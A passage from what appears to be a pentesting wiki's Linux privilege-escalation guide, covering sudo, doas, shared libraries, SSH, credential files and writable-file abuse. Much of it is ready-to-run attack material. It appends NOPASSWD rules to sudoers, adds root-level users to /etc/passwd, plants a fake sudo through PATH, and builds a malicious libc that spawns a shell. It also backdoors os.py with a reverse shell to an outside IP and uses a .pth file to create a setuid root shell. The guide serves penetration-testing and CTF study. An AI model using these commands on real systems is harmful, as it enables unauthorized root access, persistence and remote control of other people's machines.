If you have **write permissions** in the folder or on any of the created files inside the folder you can use the binary [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) to **create a sudo token for a user and PID**.\
For example, if you can overwrite the file _/var/run/sudo/ts/sampleuser_ and you have a shell as that user with PID 1234, you can **obtain sudo privileges** without needing to know the password doing:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

The file `/etc/sudoers` and the files inside `/etc/sudoers.d` configure who can use `sudo` and how. These files **by default can only be read by user root and group root**.\
**If** you can **read** this file you could be able to **obtain some interesting information**, and if you can **write** any file you will be able to **escalate privileges**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

If you can write you can abuse this permission

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Another way to abuse these permissions:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

There are some alternatives to the `sudo` binary such as `doas` for OpenBSD, remember to check its configuration at `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

If `doas` allows an editor or interpreter, check GTFOBins-style escapes:

```bash
doas vim
:!/bin/sh
```

A root-capable `doas` rule for the original Python-based `dstat` also merits a plugin-path review. Its [manual](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) and [source](https://github.com/dstat-real/dstat/blob/master/dstat) list `/usr/share/dstat/` and `/usr/local/share/dstat/` among locations for `dstat_*.py` plugins. If the current user can write and search a location actually used by the installed build, a selected plugin may run with the `doas` RunAs identity. Confirm the effective rule, plugin lookup in that build, directory and parent permissions or ACLs, and whether the caller can select a plugin; a `dstat` rule or writable directory alone is only a lead. Other `dstat` implementations can use different plugin systems. Inspect metadata passively without loading a plugin.

### Sudo Hijacking

If you know that a **user usually connects to a machine and uses `sudo`** to escalate privileges and you got a shell within that user context, you can **create a new sudo executable** that will execute your code as root and then the user's command. Then, **modify the $PATH** of the user context (for example adding the new path in .bash_profile) so when the user executes sudo, your sudo executable is executed.

Note that if the user uses a different shell (not bash) you will need to modify other files to add the new path. For example[ sudo-piggyback](https://github.com/APTy/sudo-piggyback) modifies `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. You can find another example in [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Or running something like:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## Shared Library

### ld.so

The file `/etc/ld.so.conf` indicates **where the loaded configurations files are from**. Typically, this file contains the following path: `include /etc/ld.so.conf.d/*.conf`

That means that the configuration files from `/etc/ld.so.conf.d/*.conf` will be read. This configuration files **points to other folders** where **libraries** are going to be **searched** for. For example, the content of `/etc/ld.so.conf.d/libc.conf` is `/usr/local/lib`. **This means that the system will search for libraries inside `/usr/local/lib`**.

If for some reason **a user has write permissions** on any of the paths indicated: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, any file inside `/etc/ld.so.conf.d/` or any folder within the config file inside `/etc/ld.so.conf.d/*.conf` he may be able to escalate privileges.\
Take a look at **how to exploit this misconfiguration** in the following page:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

By copying the lib into `/var/tmp/flag15/` it will be used by the program in this place as specified in the `RPATH` variable.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Then create an evil library in `/var/tmp` with `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## Capabilities

Linux capabilities provide a **subset of the available root privileges to a process**. This effectively breaks up root **privileges into smaller and distinctive units**. Each of these units can then be independently granted to processes. This way the full set of privileges is reduced, decreasing the risks of exploitation.\
Read the following page to **learn more about capabilities and how to abuse them**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## Directory permissions

In a directory, the **bit for "execute"** implies that the user affected can "**cd**" into the folder.\
The **"read"** bit implies the user can **list** the **files**, and the **"write"** bit implies the user can **delete** and **create** new **files**.

## ACLs

Access Control Lists (ACLs) represent the secondary layer of discretionary permissions, capable of **overriding the traditional ugo/rwx permissions**. These permissions enhance control over file or directory access by allowing or denying rights to specific users who are not the owners or part of the group. This level of **granularity ensures more precise access management**. Further details can be found [**here**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Give** user "kali" read and write permissions over a file:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Get** files with specific ACLs from the system:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### Hidden ACL backdoor on sudoers drop-ins

A common misconfiguration is a root-owned file in `/etc/sudoers.d/` with mode `440` that still grants write access to a low-priv user via ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

If you see something like `user:alice:rw-`, the user can append a sudo rule despite restrictive mode bits:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

This is a high-impact ACL persistence/privesc path because it is easy to miss in `ls -l`-only reviews.

## Open shell sessions

Cross-user GNU Screen access depends on the **running session's configuration and ACL**, not its version alone. [GNU Screen documents](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) that it must be built with multiuser support; `multiuser on` and an `acladd` or suitable `aclchg` grant allow another user to attach. [The manual also requires setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) for the cross-user session lookup. A visible root-owned socket or a SUID `screen` binary alone does not establish an attachable root shell. Confirm the live session is multiuser, the current user has effective input/command permission, and the shell in that session runs as the privileged owner before treating it as escalation.

### screen sessions hijacking

**List screen sessions**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![screen sessions hijacking - Socket locations (some systems expose one as symlink of the other): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Attach to a session**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## tmux sessions hijacking

This was a problem with **old tmux versions**. I wasn't able to hijack a tmux (v2.1) session created by root as a non-privileged user.

**List tmux sessions**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Socket locations (some systems expose one as symlink of the other) - tmux sessions hijacking: tmux -S /tmp/dev sess ls List using that socket, you can start a tmux session in that socket...](<../../images/image (837).png>)

**Attach to a session**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Check **Valentine box from HTB** for an example.

## SSH

### Debian OpenSSL Predictable PRNG - CVE-2008-0166

Keys generated with affected Debian or derivative OpenSSL builds during the historical vulnerable period may have predictable randomness; the host's current distribution or patched OpenSSL version does not establish how an older key was generated. Check the **specific key** against a suitable historical blacklist and its provenance. Debian's [`ssh-vulnkey` manual](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) describes checking public keys and `authorized_keys`, and [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) records the OpenSSL fix. An entry in a privileged account's `authorized_keys` is an escalation lead only if its matching private key is recoverable and the effective SSH policy still accepts that key for that account; a weak **host** key is not itself a login credential. Replace compromised keys and remove their old authorizations.

### SSH Interesting configuration values

- **PasswordAuthentication:** Specifies whether password authentication is allowed. The upstream OpenSSH default is `yes`; distribution configuration can override it.
- **PubkeyAuthentication:** Specifies whether public key authentication is allowed. The default is `yes`.
- **PermitEmptyPasswords**: When password authentication is allowed, it specifies whether the server allows login to accounts with empty password strings. The default is `no`.

### Login control files

These files influence who can log in and how:

- **`/etc/nologin`**: if present, blocks non-root logins and prints its message.
- **`/etc/securetty`**: restricts where root can log in (TTY allowlist).
- **`/etc/motd`**: post-login banner (can leak environment or maintenance details).

### PermitRootLogin

Specifies whether root can log in using ssh. The upstream OpenSSH default is `prohibit-password`; distribution configuration can override it. Possible values:

- `yes`: root can login using password and private key
- `without-password` or `prohibit-password`: root can only login with a private key
- `forced-commands-only`: Root can login only using private key and if the commands options are specified
- `no` : no

### Trusted SSH user certificate authorities

`TrustedUserCAKeys` names public keys that sshd trusts to sign **user** certificates. If the corresponding private CA key is readable by a lower-privileged user, review who may obtain a certificate and which account principals it could authenticate as. `AuthorizedPrincipalsFile` or `AuthorizedPrincipalsCommand` can restrict accepted names; when neither is configured, the certificate must contain the target account name. `PermitRootLogin prohibit-password` blocks root password authentication but can still permit certificate authentication. An exposed key path alone does not prove access: confirm the public/private key pair, effective `Match` rules, account policy, key passphrase, revocation, and accepted signature algorithms. Do not include private-key bytes in enumeration output. See the [OpenSSH server configuration manual](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

A private CA key can also be usable **without being readable** to the current user if a privilege-delegation rule lets that user invoke an unrestricted [certificate signer such as `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) under the key owner's identity. Correlate the exact allowed command and arguments with the signer account's access to the key, the public CA trusted by the effective sshd configuration, the principal accepted for the target account, certificate validity, and that account's login policy. A delegated signer command or a trusted CA file alone does not prove access to another account; do not sign a test certificate during passive enumeration.

For the separate per-account CA trust path, see [SSH certificate principal delimiter confusion](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### AuthorizedKeysFile

Specifies files that contain the public keys that can be used for user authentication. It can contain tokens like `%h`, which will be replaced by the home directory. **You can indicate absolute paths** (starting in `/`) or **relative paths from the user's home**. For example:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

That configuration will indicate that if you try to login with the **private** key of the user "**testusername**" ssh is going to compare the public key of your key with the ones located in `/home/testusername/.ssh/authorized_keys` and `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

SSH agent forwarding allows you to **use your local SSH keys instead of leaving keys** (without passphrases!) sitting on your server. So, you will be able to **jump** via ssh **to a host** and from there **jump to another** host **using** the **key** located in your **initial host**.

You need to set this option in `$HOME/.ssh.config` like this:

```
Host example.com
  ForwardAgent yes
```

Notice that if `Host` is `*` every time the user jumps to a different machine, that host will be able to access the keys (which is a security issue).

The file `/etc/ssh_config` can **override** this **options** and allow or denied this configuration.\
The file `/etc/sshd_config` can **allow** or **denied** ssh-agent forwarding with the keyword `AllowAgentForwarding` (default is allow).

If you find that Forward Agent is configured in an environment read the following page as **you may be able to abuse it to escalate privileges**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## Interesting Files

### Profiles files

The file `/etc/profile` and the files under `/etc/profile.d/` are **scripts that are executed when a user runs a new shell**. Therefore, if you can **write or modify any of them you can escalate privileges**.

```bash
ls -l /etc/profile /etc/profile.d/
```

If any weird profile script is found you should check it for **sensitive details**.

### Passwd/Shadow Files

Depending on the OS the `/etc/passwd` and `/etc/shadow` files may be using a different name or there may be a backup. Therefore it's recommended **find all of them** and **check if you can read** them to see **if there are hashes** inside the files:

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

In some occasions you can find **password hashes** inside the `/etc/passwd` (or equivalent) file

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### Writable /etc/passwd

First, generate a password with one of the following commands.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Then add the user `hacker` and add the generated password.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

E.g: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

You can now use the `su` command with `hacker:hacker`

Alternatively, you can use the following lines to add a dummy user without a password.\
WARNING: you might degrade the current security of the machine.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

NOTE: In BSD platforms `/etc/passwd` is located at `/etc/pwd.db` and `/etc/master.passwd`, also the `/etc/shadow` is renamed to `/etc/spwd.db`.

You should check if you can **write in some sensitive files**. For example, can you write to some **service configuration file**?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

For example, if the machine is running a **tomcat** server and you can **modify the Tomcat service configuration file inside /etc/systemd/,** then you can modify the lines:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Your backdoor will be executed the next time that tomcat is started.

### Check Folders

The following folders may contain backups or interesting information: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Probably you won't be able to read the last one but try)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### Weird Location/Owned files

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### Modified files in last mins

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### Sqlite DB files

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

For readable application databases, inspect table and column names for usernames and password hashes. Finding a hash, recovering its password, and proving reuse for a local account are separate steps; a generic 32-character hexadecimal string is not enough to infer MD5 or account access.

### \*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml files

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

If a readable shell history contains a `sudo` command followed by a short, password-like line, inspect the surrounding lines manually. A password entered into the normal `sudo` prompt is not saved in shell history; a following line is only a possible accidental shell input, not proof of a valid password. The `.sudo_as_admin_successful` marker records prior use, not current authorization.

### Hidden files

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### **Script/Binaries in PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### **Web files**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### **Backups**

Inspect readable files inside backup directories as well as files whose **names** contain `backup`: an archive with an opaque name or an encrypted extension can still expose old application data. An encrypted archive is only an exposure candidate. Password recovery, inspection of its contents, recovery of an application hash, and reuse of that password for a Unix account are separate steps to verify; a hash in an archive does not establish a local login.

Readable virtual-machine backups deserve the same review. A VirtualBox `.vbox` configuration can identify attached `.vdi` images and carry encrypted disk-key metadata; [VirtualBox documents that the encrypted data key is stored in the VM configuration](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). The configuration and image must both be accessible before an offline disk review is possible. A guest volume may have its own [LUKS encryption layer](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), requiring a separate key. Even after authorized decryption, old scripts or configuration may contain a password; establish that the credential is current for a host account and that its effective `sudo` policy permits a privileged command before calling this a local escalation. Inventory paths and permissions without copying, decrypting, or mounting images during passive enumeration.

When inspecting a readable archive, list member names before extracting anything: hidden authenticator files, recovery-code material, or SSH keys may be present even if the live copies are protected. File names only indicate a lead; verify the material and any account reuse separately.

Prioritize **readable archives owned by another user** in backup directories, especially root-owned archives and those accessible through group membership. An old archive can contain a configuration or authentication secret even when the live copy is protected. For a local backup UI such as [Backrest](https://garethgeorge.github.io/backrest/), check the service's effective account and whether a lower-privilege user can read its configuration or authenticate to the UI. Its [hooks](https://garethgeorge.github.io/backrest/docs/hooks) and [restic command interface](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) can operate with the daemon's file and command privileges; a loopback listener alone does not determine the impact. Backrest's `passwordBcrypt` is a base64-encoded bcrypt hash in its [authentication code](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), not a plaintext password. Confirm service identity, usable credentials, and access to the relevant plan or repository before treating an exposed archive or UI as a privilege boundary.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### Known files containing passwords

Read the code of [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS), it searches for **several possible files that could contain passwords**.\
**Another interesting tool** that you can use to do so is: [**LaZagne**](https://github.com/AlessandroZ/LaZagne) which is an open source application used to retrieve lots of passwords stored on a local computer for Windows, Linux & Mac.

If `/etc/guacamole/guacamole.properties` is readable, review its `mysql-*`, `postgresql-*`, or `sqlserver-*` database connection settings. Where the account is authorized to read the Guacamole JDBC tables, `guacamole_connection_parameter` may contain saved SSH `username`, `password`, `private-key`, or `passphrase` values. Start with connection IDs and parameter names, then inspect only relevant rows; a saved value may be a dynamic token or a vault reference rather than a reusable secret. See the [Guacamole JDBC schema](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) and [SSH connection parameters](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

The [pswm password manager](https://github.com/Julynx/pswm#usage) stores an encrypted vault at `~/.local/share/pswm/pswm` by default. If another user's vault is visible, check its ownership and whether your account can actually read it. The vault path alone does not reveal credentials; recovering its master password, finding a reusable account password, and confirming that account's privileges are separate steps.

[Passpie's default database](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) is `~/.passpie/`, with a `.keys` keyring and encrypted `.pass` credential files under group directories. A visible database directory is a path lead only: confirm access to the key and relevant encrypted entry, any required master passphrase, and whether a recovered credential belongs to a more privileged account. Passpie also supports [custom database paths](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), so the default path is not exhaustive. Automated enumeration should list metadata without exporting credentials or printing key material.

### Logs

If you can read logs, you may be able to find **interesting/confidential information inside them**. The more strange the log is, the more interesting it will be (probably).\
Also, some "**bad**" configured (backdoored?) **audit logs** may allow you to **record passwords** inside audit logs as explained in this post: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

In order to **read logs the group** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) will be really helpful.

### Shell files

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### Generic Creds Search/Regex

You should also check for files containing the word "**password**" in its **name** or inside the **content**, and also check for IPs and emails inside logs, or hashes regexps.\
I'm not going to list here how to do all of this but if you are interested you can check the last checks that [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh) perform.

## Writable files

### Python library hijacking

If you know from **where** a python script is going to be executed and you **can write inside** that folder or you can **modify python libraries**, you can modify the OS library and backdoor it (if you can write where python script is going to be executed, copy and paste the os.py library).

To **backdoor the library** just add at the end of the os.py library the following line (change IP and PORT):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### Writable `.pth` processed by `site.addsitedir()`

Do not treat `site.addsitedir(DIR)` as equivalent to `sys.path.append(DIR)`. It also processes every `*.pth` file in `DIR`. A line beginning with `import` followed by a space or tab is executed as Python code. Path lines are instead resolved relative to the site directory and added only when they exist.<sup>[[38]](#references)</sup>

This becomes a privilege escalation when a sudo-allowed or otherwise privileged Python program calls `site.addsitedir()` on a directory writable by the current user or one of their groups. The `.pth` code runs while the privileged program is setting up its import path, before its normal action is dispatched.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Executable `.pth` content must fit on one line, but semicolons allow several statements. For example, a root execution path can create a setuid Bash copy; invoke Bash with `-p` so it preserves its effective ID.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

The `-S` option only disables Python's automatic `site` initialization. It does not protect a program that explicitly imports `site` and calls `site.addsitedir()`. Remove attacker-writable directories from privileged import paths and require the directory and its `.pth` files to be owned and writable only by the privileged administrator.<sup>[[38]](#references)[[39]](#references)</sup>

### Logrotate exploitation

A privileged `logrotate` job can create a cross-user file-write path when it actually rotates a log below a directory that a lower-privileged user can replace or redirect during rotation. A writable log alone is only a lead. Confirm the exact active rule and its `create`, `olddir`, and `su` directives; the scheduler's effective identity; write and search rights on the log's parent; and whether the installed build and policy allow the destination change. A later privileged shell must also load the resulting file for a startup-file write to become command execution. Inspect the schedule, rule, version/packaging, and path metadata without triggering a rotation or attempting the race.

> [!TIP]
> Do not treat `3.18.0` or any version string alone as an exploitability cutoff. [Upstream's change log](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) records directory and symlink hardening in multiple releases, and distributions may backport fixes. The [upstream manual](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) recommends `su` when root rotates logs in directories controlled by non-privileged users; verify the effective rule and actual behavior.

More detailed information about the vulnerability can be found on this page: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

You can exploit this vulnerability with [**logrotten**](https://github.com/whotwagner/logrotten).

This vulnerability is very similar to [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nginx logs),** so whenever you find that you can alter logs, check who is managing those logs and check if you can escalate privileges substituting the logs by symlinks.

### /etc/sysconfig/network-scripts/ (Centos/Redhat)

**Vulnerability reference:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

An `ifcfg-*` file is a review lead when a lower-privileged user can create or change it **and** a privileged network-activation path will read that exact file. Confirm the effective file and directory permissions, the selected interface, the installed `ifup`/`ifdown` implementation, and who invokes it. A writable file alone does not cause execution. [Red Hat's RHEL 7 networking guide](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) distinguishes legacy network scripts from NetworkManager: the latter does not itself trigger the former. [RHEL 8 documents](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) that its default `ifup`/`ifdown` use NetworkManager, while the optional legacy package supplies shell scripts.

On a system actually using privileged legacy scripts, an unquoted, shell-sourced `ifcfg-*` assignment such as `NAME=` can cross a code-execution boundary. Verify the exact parser, value, and activation path; do not infer shell interpretation from the filename or NetworkManager's presence. A sudo-allowed wrapper that writes caller input into an `ifcfg-*` file and then calls legacy `ifup` is a separate route to this boundary even when the caller cannot directly edit the file.

For example: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Note the blank space between Network and /bin/id_)

### **init, init.d, systemd, and rc.d**

The directory `/etc/init.d` is home to **scripts** for System V init (SysVinit), the **classic Linux service management system**. It includes scripts to `start`, `stop`, `restart`, and sometimes `reload` services. These can be executed directly or through symbolic links found in `/etc/rc?.d/`. An alternative path in Redhat systems is `/etc/rc.d/init.d`.

On the other hand, `/etc/init` is associated with **Upstart**, a newer **service management** introduced by Ubuntu, using configuration files for service management tasks. Despite the transition to Upstart, SysVinit scripts are still utilized alongside Upstart configurations due to a compatibility layer in Upstart.

**systemd** emerges as a modern initialization and service manager, offering advanced features such as on-demand daemon starting, automount management, and system state snapshots. It organizes files into `/usr/lib/systemd/` for distribution packages and `/etc/systemd/system/` for administrator modifications, streamlining the system administration process.<sup>[[21]](#references)</sup>

## Other Tricks

### NFS Privilege escalation


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### Escaping from restricted Shells


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## Android rooting frameworks: manager-channel abuse

Android rooting frameworks commonly hook a syscall to expose privileged kernel functionality to a userspace manager. Weak manager authentication (e.g., signature checks based on FD-order or poor password schemes) can enable a local app to impersonate the manager and escalate to root on already-rooted devices. Learn more and exploitation details here:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## VMware Tools service discovery LPE (CWE-426) via regex-based exec (CVE-2025-41244)

Regex-driven service discovery in VMware Tools/Aria Operations can extract a binary path from process command lines and execute it with -v under a privileged context. Permissive patterns (e.g., using \S) may match attacker-staged listeners in writable locations (e.g., /tmp/httpd), leading to execution as root (CWE-426 Untrusted Search Path).<sup>[[27]](#references)</sup>

Learn more and see a generalized pattern applicable to other discovery/monitoring stacks here:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## Kernel Security Protections

